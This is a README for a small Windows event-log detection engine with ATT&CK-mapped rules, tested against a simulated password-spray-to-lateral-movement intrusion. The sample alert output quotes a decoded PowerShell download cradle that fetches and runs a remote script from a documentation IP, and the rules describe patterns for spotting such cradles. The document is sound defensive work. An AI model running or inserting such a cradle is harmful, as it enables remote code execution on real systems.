# windows-threat-detections

A small detection engine plus a set of **MITRE ATT&CK-mapped detection rules** for Windows event logs, tested against a simulated intrusion: password spray → compromised account → encoded PowerShell → privilege escalation → lateral movement → covering tracks.

Every rule is tested in two directions: it **must fire** on the attack, and it **must stay quiet** on a full day of normal activity (457 benign events: logons, normal typos, routine PowerShell, legitimate service installs and group changes).

## Detection output on the attack scenario

```
2026-11-20T02:12:20Z  HIGH     R002  [T1110.003]          DC-01   Password spray: 8 distinct users from 203.0.113.77 within 10 min
2026-11-20T02:16:00Z  CRITICAL R003  [T1110.003, T1078]   WS-17   12 failures across 12 accounts, then success for jsmith
2026-11-20T02:19:00Z  HIGH     R004  [T1059.001, T1027]   WS-17   Encoded PowerShell | decoded: IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.77/stage2.ps1')
2026-11-20T02:27:00Z  HIGH     R005  [T1098]              WS-17   jsmith added to Administrators
2026-11-20T02:39:00Z  HIGH     R006  [T1543.003, T1569.002, T1021.002]  FS-01  PSEXESVC service installed
2026-11-20T02:59:00Z  CRITICAL R007  [T1070.001]          FS-01   Security log cleared
2026-11-20T04:01:12Z  MEDIUM   R001  [T1110.001]          DC-01   Brute force: 10 failures for 'administrator' within 5 min
```

Read top to bottom, the alerts tell the story of the intrusion, which is what an analyst needs at 2 a.m.

## Rules

| ID | Detection | Type | ATT&CK | Event IDs |
|---|---|---|---|---|
| R001 | Brute force against one account | threshold | T1110.001 | 4625 |
| R002 | Password spray from one source | threshold (distinct users) | T1110.003 | 4625 |
| R003 | Successful logon right after a spray | sequence | T1110.003, T1078 | 4625 → 4624 |
| R004 | Encoded / obfuscated PowerShell (payload auto-decoded) | match | T1059.001, T1027 | 4688 |
| R005 | Account added to a privileged group | match | T1098 | 4732, 4728, 4756 |
| R006 | Suspicious service install (PsExec-style lateral movement) | match | T1543.003, T1569.002, T1021.002 | 7045 |
| R007 | Security audit log cleared | match | T1070.001 | 1102 |

## Rule format

Rules are YAML, inspired by [Sigma](https://github.com/SigmaHQ/sigma) but simplified:

```yaml
id: R002
title: Password spray from a single source
type: threshold
severity: high
attack: [T1110.003]
select:
  EventID: 4625
group_by: IpAddress
distinct: TargetUserName   # count distinct users, not raw events
count: 8
window_minutes: 10
```

Field operators: exact match (single value or list), `|contains`, `|endswith`, `|re`.
Rule types: `match` (single event), `threshold` (N events or N distinct values per key in a sliding window, one alert per burst), `sequence` (threshold stage followed by a matching event for the same key).

## Usage

```bash
pip install -r requirements.txt
python -m detector.cli --events data/attack_scenario.jsonl
python -m detector.cli --events data/baseline_benign.jsonl    # 0 alerts
python -m pytest -q
```

Events are JSON lines with Windows event fields (`TimeCreated`, `EventID`, `Computer`, `TargetUserName`, `IpAddress`, `CommandLine`, ...). To use real logs, export with PowerShell, for example: `Get-WinEvent -LogName Security | ConvertTo-Json`, then flatten to one event per line.

## Sample data

`generate_sample_data.py` creates the synthetic logs deterministically. All IP addresses are from RFC 5737 documentation ranges, and the PowerShell payload only references a documentation IP.

## Tuning notes

- Thresholds are starting points. In production, tune `count` and `window_minutes` against your own baseline. The benign-baseline test exists to catch rules that get too noisy.
- R004 is intentionally broad (`-e`, `-enc`, download cradles). Expect some admin scripts to trigger it; allowlist by parent process or signed script path rather than loosening the rule.
